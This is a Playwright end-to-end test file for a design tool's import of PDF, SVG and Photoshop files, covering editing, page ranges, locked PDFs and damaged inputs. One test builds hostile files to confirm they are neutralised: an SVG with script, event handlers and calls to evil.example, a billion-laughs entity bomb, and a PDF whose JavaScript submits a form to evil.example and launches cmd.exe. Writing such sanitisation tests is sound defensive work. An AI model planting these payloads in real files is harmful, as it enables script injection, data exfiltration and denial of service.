/**
 * Files of other programs: chrome.pdf (Chrome), word.pdf and powerpoint.pdf (Office), chart.svg and
 * chart-type3.pdf (matplotlib), locked.pdf (MuPDF), all made for this test. poster.psd is written by
 * packages/import/tests/make-poster.ts, because there was no Photoshop to save one with.
 */
import { readFileSync } from "node:fs";
import type { Page } from "@playwright/test";
import { onePage, pdfOf } from "../../../packages/import/tests/make-pdf.ts";
import { expect, needs, test } from "./fixtures.ts";
import { canvas, createProject, undo, waitSaved } from "./helpers.ts";

test.describe.configure({ timeout: 90_000 });
test.beforeEach(async ({ page }) => {
  await needs(page, "drawing in a worker");
  await page.addInitScript(() => {
    Object.assign(window, { showOpenFilePicker: undefined, showSaveFilePicker: undefined });
  });
});

interface Given {
  name: string;
  data: Buffer;
}
const made = (name: string): Given => ({
  name,
  data: readFileSync(new URL(`./files/import/${name}`, import.meta.url)),
});
const given = (name: string, data: string | Uint8Array): Given => ({
  name,
  data: Buffer.from(data),
});

/** Lets files go over a place, as the browser reports it. */
const drop = async (page: Page, target: ReturnType<Page["locator"]>, files: Given[]) => {
  await target.evaluate(
    (el, list) => {
      const data = new DataTransfer();
      for (const { name, base64 } of list) {
        data.items.add(new File([Uint8Array.from(atob(base64), (c) => c.charCodeAt(0))], name));
      }
      const box = el.getBoundingClientRect();
      const at = {
        clientX: box.x + box.width / 2,
        clientY: box.y + box.height / 2,
        bubbles: true,
        cancelable: true,
        dataTransfer: data,
      };
      el.dispatchEvent(new DragEvent("dragenter", at));
      el.dispatchEvent(new DragEvent("dragover", at));
      el.dispatchEvent(new DragEvent("drop", at));
    },
    files.map((f) => ({ name: f.name, base64: f.data.toString("base64") })),
  );
};
const choose = async (page: Page, file: Given) => {
  const chooser = page.waitForEvent("filechooser");
  await page.getByRole("button", { name: "More", exact: true }).click();
  await page.getByRole("menuitem", { name: "Import .rune" }).click();
  await (await chooser).setFiles({
    name: file.name,
    mimeType: "application/octet-stream",
    buffer: file.data,
  });
};
const report = (page: Page, name: string) =>
  page.getByRole("dialog", { name: `${name} was imported` });
const refused = (page: Page, name: string) =>
  page.getByRole("dialog", { name: `${name} was not imported` });
const done = async (page: Page, name: string) => {
  const dialog = report(page, name);
  await expect(dialog).toBeVisible({ timeout: 30_000 });
  const words = await dialog.innerText();
  await dialog.getByRole("button", { name: "Done" }).click();
  await expect(dialog).toBeHidden();
  return words;
};
const sheet = (page: Page) => page.locator('iframe[title="Page preview"]');
/** For the eye: beside the picture of the same page from its own program. */
const look = async (page: Page, name: string) => {
  await page.waitForTimeout(700);
  await sheet(page).screenshot({ path: `test-results/import/${name}.png` });
};

test("a page of Chrome becomes a project with words, shapes and a report", async ({ page }) => {
  await page.goto("/");
  await drop(page, page.locator("main").first(), [made("chrome.pdf")]);
  const dialog = page.getByRole("dialog", { name: "chrome.pdf" });
  await expect(dialog.locator("img")).toBeVisible({ timeout: 30_000 });
  await page.screenshot({ path: "test-results/import/dialog-pdf.png" });
  await dialog.getByRole("button", { name: "Import", exact: true }).click();
  await expect(report(page, "chrome.pdf")).toBeVisible({ timeout: 30_000 });
  await page.screenshot({ path: "test-results/import/dialog-report.png" });
  expect(await done(page, "chrome.pdf")).toContain("texts that can be edited");
  const text = canvas(page).getByText("Autumn market");
  await expect(text).toBeVisible();
  await expect(canvas(page).getByText("On the old square behind")).toBeVisible();
  // One bold word stands out of its line.
  const line = canvas(page).getByText("Fresh bread");
  const weight = (it: typeof line) => it.evaluate((el) => getComputedStyle(el).fontWeight);
  expect(await weight(line.last())).toBe("400");
  expect(await weight(canvas(page).getByText("apples", { exact: true }))).toBe("700");
  await look(page, "chrome");
  // Words are words: they can be written over.
  await text.dblclick();
  await page.keyboard.press("Control+A");
  await page.keyboard.type("Winter market");
  await page.keyboard.press("Escape");
  await expect(canvas(page).getByText("Winter market")).toBeVisible();
  await waitSaved(page);
});

for (const [name, words] of [
  ["word.pdf", null],
  ["powerpoint.pdf", "Three steps to a quiet"],
  ["chart-type3.pdf", null],
] as const) {
  test(`${name} opens as objects`, async ({ page }) => {
    await page.goto("/");
    await choose(page, made(name));
    const dialog = page.getByRole("dialog", { name });
    await dialog.getByRole("button", { name: "Import", exact: true }).click({ timeout: 30_000 });
    const said = await done(page, name);
    console.log(name, said.replace(/\n+/g, " | "));
    if (words) await expect(canvas(page).getByText(words)).toBeVisible();
    await expect(canvas(page).locator("[data-rune-id]").nth(5)).toBeAttached();
    await look(page, name.replace(".pdf", ""));
  });
}

test("pages as pictures keep their look, and their words can be found", async ({ page }) => {
  await page.goto("/");
  await choose(page, made("powerpoint.pdf"));
  const dialog = page.getByRole("dialog", { name: "powerpoint.pdf" });
  await dialog.getByRole("radio", { name: "Pictures" }).click({ timeout: 30_000 });
  await dialog.getByRole("button", { name: "Import", exact: true }).click();
  await done(page, "powerpoint.pdf");
  await expect(canvas(page).locator("img")).toHaveCount(1);
  await expect(canvas(page).getByText("Tell everybody")).toBeAttached();
  await look(page, "powerpoint-picture");
});

test("a chart in SVG lands on the page with live text, in one step", async ({ page }) => {
  await createProject(page, "Chart");
  await drop(page, canvas(page).locator("body"), [made("chart.svg")]);
  console.log((await done(page, "chart.svg")).replace(/\n+/g, " | "));
  await expect(canvas(page).locator("svg").first()).toBeVisible();
  await look(page, "chart");
  await undo(page);
  await expect(canvas(page).locator("svg")).toHaveCount(0);
});

test("a Photoshop file becomes a page with its layers", async ({ page }) => {
  await createProject(page, "Poster");
  await drop(page, canvas(page).locator("body"), [made("poster.psd")]);
  await expect(report(page, "poster.psd")).toBeVisible({ timeout: 30_000 });
  const dialog = report(page, "poster.psd");
  console.log((await dialog.innerText()).replace(/\n+/g, " | "));
  await dialog.getByRole("button", { name: "Show" }).click();
  await expect(canvas(page).getByText("Market day")).toBeVisible();
  await expect(canvas(page).getByText("Saturday, nine to one")).toBeVisible();
  await look(page, "poster");
  await waitSaved(page);
  await page.reload();
  await expect(sheet(page)).toBeVisible();
});

test("a locked PDF asks for its password", async ({ page }) => {
  const said: string[] = [];
  page.on("console", (m) => said.push(m.text()));
  // What reaches the reader, in the order it was typed.
  await page.addInitScript(() => {
    const tried: unknown[] = [];
    Object.assign(window, { tried });
    const post = Worker.prototype.postMessage;
    Worker.prototype.postMessage = function (this: Worker, ...args: unknown[]) {
      const { job } = (args[0] ?? {}) as { job?: { kind: string; password?: string } };
      if (job?.kind === "open") tried.push(job.password ?? null);
      return Reflect.apply(post, this, args);
    } as typeof post;
  });
  const tried = () => page.evaluate(() => (window as unknown as { tried: unknown[] }).tried);
  await page.goto("/");
  await choose(page, made("locked.pdf"));
  const dialog = page.getByRole("dialog", { name: "Locked PDF" });
  const field = dialog.getByLabel("Password");
  await field.fill("apple");
  await dialog.getByRole("button", { name: "Open" }).click();
  await expect(dialog.getByText("This is not the password.")).toBeVisible();
  await expect(field).toBeFocused();
  await expect(field).toHaveValue("");
  await field.fill("pear");
  await page.keyboard.press("Enter");
  await expect.poll(tried).toEqual([null, "apple", "pear"]);
  await page
    .getByRole("dialog", { name: "locked.pdf" })
    .getByRole("button", { name: "Import", exact: true })
    .click({ timeout: 30_000 });
  const list = report(page, "locked.pdf");
  await expect(list).toBeVisible({ timeout: 30_000 });
  await expect(list).not.toContainText(/\b(?:apple|pear)\b/);
  await done(page, "locked.pdf");
  await expect(canvas(page).getByText("Behind the lock")).toBeVisible();
  // A password is for the moment: it is written nowhere.
  expect(said.filter((text) => /\b(?:apple|pear)\b/.test(text))).toEqual([]);
  const kept = await page.evaluate(() =>
    JSON.stringify([{ ...localStorage }, { ...sessionStorage }]),
  );
  expect(kept).not.toMatch(/\b(?:apple|pear)\b/);
});

const pages = (n: number) => {
  const first = 3 + n;
  return pdfOf([
    "<< /Type /Catalog /Pages 2 0 R >>",
    `<< /Type /Pages /Kids [${Array.from({ length: n }, (_, i) => `${3 + i} 0 R`).join(" ")}] /Count ${n} >>`,
    ...Array.from(
      { length: n },
      (_, i) =>
        `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 200] /Contents ${first + 1 + i} 0 R /Resources << /Font << /F1 ${first} 0 R >> >> >>`,
    ),
    "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
    ...Array.from({ length: n }, (_, i) => ({
      dict: "",
      stream: `BT /F1 24 Tf 40 100 Td (Sheet ${i + 1}) Tj ET`,
    })),
  ]);
};

test("pages of a long PDF are chosen, by mouse or by number", async ({ page }) => {
  await createProject(page, "Long");
  await drop(page, canvas(page).locator("body"), [given("long.pdf", pages(30))]);
  const dialog = page.getByRole("dialog", { name: "long.pdf" });
  const range = dialog.getByRole("textbox", { name: "Pages" });
  await expect(range).toHaveValue("1-20", { timeout: 30_000 });
  await expect(dialog.locator("img").first()).toBeVisible();
  // Every page in view gets its picture, in the shape of the page.
  for (let n = 1; n <= 12; n++) {
    const sheet = dialog.locator("label", { hasText: new RegExp(`^${n}$`) }).locator("img");
    await expect(sheet).toBeVisible({ timeout: 20_000 });
    const { width, height } = (await sheet.boundingBox()) ?? { width: 0, height: 1 };
    expect(width / height).toBeCloseTo(1.5, 1);
  }
  await page.screenshot({ path: "test-results/import/dialog-pages.png" });
  await range.fill("40");
  await expect(dialog.getByText("Write page numbers from 1 to 30")).toBeVisible();
  await range.fill("2, 5-6");
  await expect(dialog.getByRole("checkbox", { name: "Page 5" })).toBeChecked();
  await dialog.getByRole("checkbox", { name: "Page 5" }).press("Space");
  await expect(range).toHaveValue("2, 6");
  await dialog.getByRole("button", { name: "Import 2 pages" }).click();
  const list = report(page, "long.pdf");
  await expect(list).toContainText("28 pages of the file not opened", { timeout: 30_000 });
  await list.getByRole("button", { name: "Show" }).click();
  await expect(canvas(page).getByText("Sheet 2")).toBeVisible();
});

test("nothing in a file runs, and nothing is asked of the network", async ({ page, traffic }) => {
  await createProject(page, "Hostile");
  const body = canvas(page).locator("body");
  const evil = "https://evil.example";
  await drop(page, body, [
    given(
      "evil.svg",
      `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="200" height="100" onload="alert(1)">
        <style>@import url(${evil}/a.css); rect { fill: url(${evil}/b.svg#x) }</style>
        <script>alert(2)</script><image href="${evil}/c.png" width="10" height="10"/>
        <foreignObject width="50" height="50"><iframe xmlns="http://www.w3.org/1999/xhtml" src="${evil}/d"/></foreignObject>
        <a xlink:href="javascript:alert(3)"><text x="10" y="40">Harmless words</text></a>
        <rect width="50" height="20" onclick="alert(4)"/></svg>`,
    ),
  ]);
  await done(page, "evil.svg");
  await expect(canvas(page).getByText("Harmless words")).toBeAttached();
  await expect(
    canvas(page).locator("script, iframe, foreignObject, [onload], [onclick]"),
  ).toHaveCount(0);
  await expect(canvas(page).locator('a[href^="javascript" i]')).toHaveCount(0);

  // Names of its own in a file are never written out: ten to the ninth laughs would be.
  await drop(page, body, [
    given(
      "laughs.svg",
      `<!DOCTYPE svg [<!ENTITY a "ha">${"bcdefghij"
        .split("")
        .map((c, i) => `<!ENTITY ${c} "${`&${"abcdefghi"[i]};`.repeat(10)}">`)
        .join("")}]><svg xmlns="http://www.w3.org/2000/svg"><text>&j;</text></svg>`,
    ),
  ]);
  const since = Date.now();
  await done(page, "laughs.svg");
  expect(Date.now() - since).toBeLessThan(10_000);
  await expect(canvas(page).getByText("ha", { exact: true })).toHaveCount(0);

  await drop(page, body, [
    given(
      "evil.pdf",
      onePage(
        "BT /F1 20 Tf 20 100 Td (Calm page) Tj ET",
        "",
        [
          `<< /Type /Annot /Subtype /Link /Rect [0 0 300 200] /A << /S /JavaScript /JS (app.alert\\(5\\)) >> >>`,
          `<< /Type /Annot /Subtype /Link /Rect [0 0 300 200] /A << /S /Launch /F (cmd.exe) >> >>`,
        ],
        "/Annots [6 0 R 7 0 R]",
        `/OpenAction << /S /JavaScript /JS (app.alert\\(6\\); this.submitForm\\("${evil}"\\)) >>`,
      ),
    ),
  ]);
  const dialog = page.getByRole("dialog", { name: "evil.pdf" });
  await dialog.getByRole("button", { name: "Import", exact: true }).click({ timeout: 30_000 });
  await report(page, "evil.pdf").getByRole("button", { name: "Show" }).click({ timeout: 30_000 });
  await expect(canvas(page).getByText("Calm page")).toBeVisible();
  expect(traffic.urls.filter((u) => u.includes("evil"))).toEqual([]);
});

test("damaged and endless files are refused in words and change nothing", async ({
  page,
  traffic,
}) => {
  await createProject(page, "Trouble");
  await waitSaved(page);
  const poster = made("poster.psd").data;
  const huge = Buffer.from(poster);
  huge.writeUInt32BE(300_000, 14);
  huge.writeUInt32BE(300_000, 18);
  const chrome = made("chrome.pdf").data;
  const chart = made("chart.svg").data;
  const png = Buffer.from(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==",
    "base64",
  );
  const list: Given[] = [
    given("half.psd", poster.subarray(0, poster.length / 2)),
    given("half.pdf", chrome.subarray(0, chrome.length / 2)),
    given("half.svg", chart.subarray(0, chart.length / 2)),
    given("picture.psd", png),
    given("cut.psd", poster.subarray(0, 4000)),
    given("huge.psd", huge),
    given("cut.pdf", chrome.subarray(0, 600)),
    given("words.pdf", "not a pdf"),
    given("old.ai", "%!PS-Adobe-3.0 EPSF-3.0"),
    given("broken.svg", "<svg><g></svg>"),
  ];
  for (const file of list) {
    await drop(page, canvas(page).locator("body"), [file]);
    const dialog = refused(page, file.name);
    await expect(dialog.getByRole("alert")).not.toBeEmpty({ timeout: 30_000 });
    console.log(file.name, await dialog.getByRole("alert").innerText());
    await dialog.getByRole("button", { name: "Done" }).click();
    await expect(dialog).toBeHidden();
  }
  await expect(page.getByRole("button", { name: "Undo" })).toBeDisabled();
  expect(traffic.urls.filter((u) => u.includes("example"))).toEqual([]);
});

test("a wrong ending on the start page ends in a sentence", async ({ page }) => {
  await page.goto("/");
  await drop(page, page.locator("main").first(), [given("words.png", "not a picture")]);
  await expect(page.getByText('Could not import "words.png".')).toBeVisible({ timeout: 30_000 });
  await expect(page.getByRole("heading", { name: "No projects" })).toBeVisible();
  // The ending does not count where the file itself says what it is.
  await drop(page, page.locator("main").first(), [{ ...made("chart.svg"), name: "chart.pdf" }]);
  await expect(report(page, "chart.pdf")).toBeVisible({ timeout: 30_000 });
});
